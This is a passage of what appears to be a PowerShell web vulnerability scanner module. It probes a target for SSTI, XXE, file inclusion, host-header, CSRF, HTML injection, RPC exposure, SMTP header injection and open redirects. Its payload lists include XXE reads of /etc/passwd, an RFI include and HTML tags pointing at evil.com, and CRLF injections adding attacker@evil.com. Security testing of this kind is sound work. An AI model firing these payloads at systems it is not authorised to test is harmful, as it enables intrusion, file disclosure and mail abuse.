                                $results += Add-Finding -Type "Command Injection" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Command injection in parameter '$($kv[0])' ($($p.type))" -Detail "Payload: $($p.cmd)" -Recommendation "Use parameterized commands, validate input" -Confidence 85
                                break
                            }
                        }
                    }
                }
            }
        }
    }
    return $results
}

function Invoke-SSTITest {
    param([string]$Url, [string]$Domain)
    $results = @()
    $sstiParams = @("name","user","username","message","template","view","file","filename","page","lang","language","locale","timezone")
    $payloads = @(
        @{payload="{{7*7}}"; detect="49"; engine="Various"}
        @{payload="${7*7}"; detect="49"; engine="Various"}
        @{payload="<%=7*7%>"; detect="49"; engine="ERB"}
        @{payload="{{7*'7'}}"; detect="7777777"; engine="Jinja2"}
        @{payload="${7*7}"; detect="49"; engine="Freemarker"}
        @{payload="#{7*7}"; detect="49"; engine="Ruby"}
        @{payload='${{7*7}}'; detect="49"; engine="Handlebars"}
        @{payload="*{7*7}"; detect="49"; engine="Java"}
    )

    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2 -and $kv[0].ToLower() -in $sstiParams) {
                    foreach ($p in $payloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($p.payload)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5
                        if ($resp -and $resp.Content -match $p.detect) {
                            Write-Log "SSTI on '$($kv[0])' ($($p.engine))" -Color "Red" -Prefix "!"
                            $results += Add-Finding -Type "SSTI" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Server-Side Template Injection in '$($kv[0])' ($($p.engine))" -Detail "Payload: $($p.payload)" -Recommendation "Sanitize template input, sandbox template engine" -Confidence 85
                            break
                        }
                    }
                }
            }
        }
    }
    return $results
}

function Invoke-XXETest {
    param([string]$Url, [string]$Domain)
    $results = @()
    $xxePayloads = @(
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///C:/windows/win.ini">]><root>&test;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % test SYSTEM "file:///etc/passwd">%test;]>'
    )

    # Only test endpoints that accept XML
    $xmlEndpoints = @("/api","/api/v1","/api/v2","/graphql","/soap","/xml","/ws","/webservice")
    foreach ($ep in $xmlEndpoints) {
        $testUrl = $Url.TrimEnd('/') + $ep
        foreach ($xxe in $xxePayloads) {
            $resp = Invoke-SafeRequest -Uri $testUrl -Method POST -Body $xxe -ContentType "application/xml" -Timeout 8
            if ($resp -and $resp.Content -match "root:|\[fonts\]|ROOT|bin/") {
                Write-Log "XXE detected on $ep" -Color "Red" -Prefix "!"
                $results += Add-Finding -Type "XXE" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "XXE vulnerability on endpoint $ep" -Detail "XML External Entity injection successful" -Recommendation "Disable external entity processing" -Confidence 85
                break
            }
        }
    }
    return $results
}

function Invoke-FileInclusion {
    param([string]$Url, [string]$Domain)
    $results = @()
    $fiParams = @("file","page","include","inc","require","read","view","content","template","mode","load","document","folder","path","dir","show","filename","cat","dir","open","locale","lang","language")
    $payloads = @(
        @{path="/etc/passwd"; indicator="root:"; type="LFI (Unix)"}
        @{path="c:\windows\win.ini"; indicator="[fonts]"; type="LFI (Windows)"}
        @{path="../../etc/passwd"; indicator="root:"; type="LFI (Path Traversal)"}
        @{path="php://filter/convert.base64-encode/resource=index"; indicator=""; type="PHP Wrapper"}
        @{path="http://evil.com/evil.txt?"; indicator=""; type="RFI"}
        @{path="data://text/plain;base64,dGVzdA=="; indicator="test"; type="PHP Data Wrapper"}
        @{path="expect://id"; indicator="uid="; type="PHP Expect"}
    )

    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2 -and $kv[0].ToLower() -in $fiParams) {
                    foreach ($p in $payloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($p.path)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8
                        if ($resp -and $resp.Content -match $p.indicator -and $p.indicator -ne "") {
                            Write-Log "File inclusion on '$($kv[0])' ($($p.type))" -Color "Red" -Prefix "!"
                            $results += Add-Finding -Type $p.type -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "File inclusion via parameter '$($kv[0])' ($($p.type))" -Detail "Payload: $($p.path)" -Recommendation "Validate file paths, disable allow_url_include" -Confidence 85
                            break
                        }
                    }
                }
            }
        }
    }
    return $results
}

function Invoke-HostHeaderTest {
    param([string]$Url, [string]$Domain)
    $results = @()
    $testHosts = @("evil.com", "localhost", "127.0.0.1", "0.0.0.0", "unknown.$Domain")
    foreach ($testHost in $testHosts) {
        $resp = Invoke-SafeRequest -Uri $Url -Headers @{"Host"=$testHost} -Timeout 8
        if ($resp -and $resp.StatusCode -eq 200) {
            if ($resp.Content -match "evil\.com|localhost|invalid host|bad host") {
                Write-Log "Host header injection via '$testHost'" -Color "Red" -Prefix "!"
                $results += Add-Finding -Type "Host Header Injection" -Severity "Medium" -Domain $Domain -Url $Url -Finding "Host header injection with '$testHost'" -Detail "Server processed request with modified Host header" -Recommendation "Validate Host header against whitelist" -Confidence 70
                break
            }
        }
        # Check cache poisoning via different host
        $resp2 = Invoke-SafeRequest -Uri $Url -Timeout 8
        $hash1 = Get-ResponseHash $resp
        $hash2 = Get-ResponseHash $resp2
        if ($hash1 -ne $hash2 -and $hash1 -ne "" -and $hash2 -ne "") {
            $results += Add-Finding -Type "Host Header Injection" -Severity "Medium" -Domain $Domain -Url $Url -Finding "Possible cache poisoning via Host header" -Detail "Different responses for different Host values" -Recommendation "Validate Host header" -Confidence 50
        }
    }
    return $results
}

function Invoke-CSRFTest {
    param([string]$Url, [string]$Domain)
    $results = @()
    $resp = Invoke-SafeRequest -Uri $Url -Timeout 10
    if ($resp -and $resp.Content -match '<form') {
        $forms = [regex]::Matches($resp.Content, '<form[^>]*>', [System.Text.RegularExpressions.RegexOptions]::IgnoreCase)
        foreach ($form in $forms) {
            $formTag = $form.Value
            if ($formTag -notmatch 'csrf|token|nonce|authenticity_token|_token|xsrf') {
                Write-Log "Form without CSRF token detected" -Color "Yellow" -Prefix "?"
                $results += Add-Finding -Type "CSRF" -Severity "Medium" -Domain $Domain -Url $Url -Finding "Form missing CSRF protection token" -Detail "Form tag: $formTag" -Recommendation "Implement anti-CSRF tokens on all state-changing forms" -Confidence 70
            }
        }
    }
    return $results
}

function Invoke-HTMLInjection {
    param([string]$Url, [string]$Domain)
    $results = @()
    $htmlPayloads = @("<h1>INJECTED</h1>", "<marquee>XSS</marquee>", "<div style='background:url(http://evil.com/)'>", "<img src='http://evil.com/track.gif'>", "<iframe src='http://evil.com/'></iframe>", "<link rel='stylesheet' href='http://evil.com/evil.css'>", "<meta http-equiv='refresh' content='0;url=http://evil.com/'>", "<base href='http://evil.com/'>", "<embed src='http://evil.com/evil.swf'>", "<object data='http://evil.com/evil.swf'></object>", "<form action='http://evil.com/'><input type='submit'></form>")
    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2) {
                    foreach ($payload in $htmlPayloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($payload)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5
                        if ($resp -and $resp.Content -match [regex]::Escape($payload)) {
                            $results += Add-Finding -Type "HTML Injection" -Severity "High" -Domain $Domain -Url $testUrl -Finding "HTML injection in parameter '$($kv[0])'" -Detail "HTML tags reflected and rendered: $payload" -Recommendation "Encode HTML special characters in output" -Confidence 85
                        }
                    }
                }
            }
        }
    }
    return $results
}

function Invoke-TRPCTest {
    param([string]$Url, [string]$Domain)
    $results = @()
    $trpcPaths = @("/trpc", "/api/trpc", "/_trpc", "/rpc", "/api/rpc", "/jsonrpc", "/api/jsonrpc", "/xmlrpc", "/api/xmlrpc", "/xmlrpc.php", "/json-rpc", "/api/json-rpc")
    foreach ($path in $trpcPaths) {
        $testUrl = $Url.TrimEnd('/') + $path
        try {
            $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5 -Method POST -Body '{"method":"system.listMethods","params":[],"id":1}' -ContentType "application/json"
            if ($resp -and $resp.StatusCode -eq 200 -and $resp.Content.Length -gt 20) {
                $results += Add-Finding -Type "RPC Exposure" -Severity "High" -Domain $Domain -Url $testUrl -Finding "XML/JSON-RPC endpoint exposed: $path" -Detail "Remote procedure call endpoint responds to method listing" -Recommendation "Restrict or disable RPC endpoints if not required" -Confidence 85
                Write-Log "RPC endpoint: $path" -Color "Yellow" -Prefix "?"
            }
        } catch {}
    }
    return $results
}

function Invoke-IMAPSMTPInjection {
    param([string]$Url, [string]$Domain)
    $results = @()
    $contactPaths = @("/contact", "/feedback", "/support", "/report", "/api/contact", "/api/feedback", "/api/support", "/send", "/api/send", "/mail", "/api/mail", "/email", "/api/email")
    $injectionPayloads = @("test@test.com%0d%0aCc:attacker@evil.com", "test@test.com%0d%0aBcc:attacker@evil.com", "test@test.com%0d%0aTo:attacker@evil.com", "%0d%0aRCPT TO:attacker@evil.com", "%0d%0aDATA%0d%0aTest", "%0d%0a%0d%0aSPAM")
    foreach ($path in $contactPaths) {
        $testUrl = $Url.TrimEnd('/') + $path
        foreach ($payload in $injectionPayloads) {
            $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 6 -Method POST -Body "email=$payload&message=test" -ContentType "application/x-www-form-urlencoded"
            if ($resp -and $resp.StatusCode -eq 200) {
                $results += Add-Finding -Type "SMTP/IMAP Injection" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Possible SMTP/IMAP injection via email field" -Detail "CRLF injection in email parameter may allow SMTP header manipulation" -Recommendation "Sanitize CRLF characters in email inputs" -Confidence 50
                Write-Log "Possible SMTP injection at $path" -Color "Red" -Prefix "!"
            }
        }
    }
    return $results
}

function Invoke-OpenRedirectAdvanced {
    param([string]$Url, [string]$Domain)
    $results = @()
    $urlSchemePayloads = @("///evil.com", "//evil.com", "////evil.com", "https:evil.com", "http:evil.com", "//evil.com%2f..", "//evil.com/", "/\\evil.com", "https://evil.com%23", "https://evil.com%40", "javascript:alert(1)", "data:text/html,<script>alert(1)</script>", "vbscript:msgbox(1)", "file:///etc/passwd", "tel:1234567890", "mailto:test@evil.com")
    $redirectParams = @("url","redirect","return","next","target","dest","destination","redirect_uri","redirect_url","continue","to","out","view","dir","location","path","page","link","redirectTo","Redirect","redirect-to","goto","domain","site","host","forward","forwardTo","decode","reference","referer","referrer","back","cancel","callback","href","ref","src","load","read","view","file","folder","download","upload","ajax","src","source","redirect_uri","redirect_url","return_uri","return_url","next_url","next_uri","success_url","success_uri","failure_url","failure_uri","cancel_url","cancel_uri","fallback_url","fallback_uri","post_redirect","redirect","RedirectUrl","redirectUrl","ServiceUrl","serviceUrl","service_url","url_redirect","url_forward","forward_url","forward_uri","action","form_action","formAction","data_action","data-action","data-url","data-uri")
    if ($Url -match "\?") {
        $parsed = [System.Uri]$Url
        if ($parsed.Query) {
            $q = $parsed.Query.TrimStart('?')
            $pairs = $q -split '&'
            foreach ($pair in $pairs) {
                $kv = $pair -split '=', 2
                if ($kv.Count -eq 2 -and $kv[0].ToLower() -in $redirectParams) {
                    foreach ($payload in $urlSchemePayloads) {
                        $encoded = [System.Net.WebUtility]::UrlEncode($payload)
                        $testUrl = $Url -replace [regex]::Escape($kv[1]), $encoded
                        try {
                            $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5 -MaximumRedirection 0
                            if ($resp -and $resp.StatusCode -in @(301,302,303,307,308)) {
                                $loc = if ($resp.Headers -and $resp.Headers["Location"]) { $resp.Headers["Location"] }
                                if ($loc -and $loc -match "^(///|//|javascript:|data:|vbscript:|file:|tel:|mailto:)") {
                                    $results += Add-Finding -Type "Open Redirect (Advanced)" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Open redirect via protocol scheme: '$($kv[0])' -> $loc" -Detail "Supports non-standard redirect schemes: $loc" -Recommendation "Validate redirect URLs against strict allowlist" -Confidence 90
                                    Write-Log "Advanced redirect: $($kv[0]) -> $loc" -Color "Red" -Prefix "!"
                                }
                            }
                        } catch {}
                    }
                }
            }
        }
    }
    return $results
}

$global:SOWebLoaded = $true
Write-Log "Web Scanner module loaded" -Color "Green"
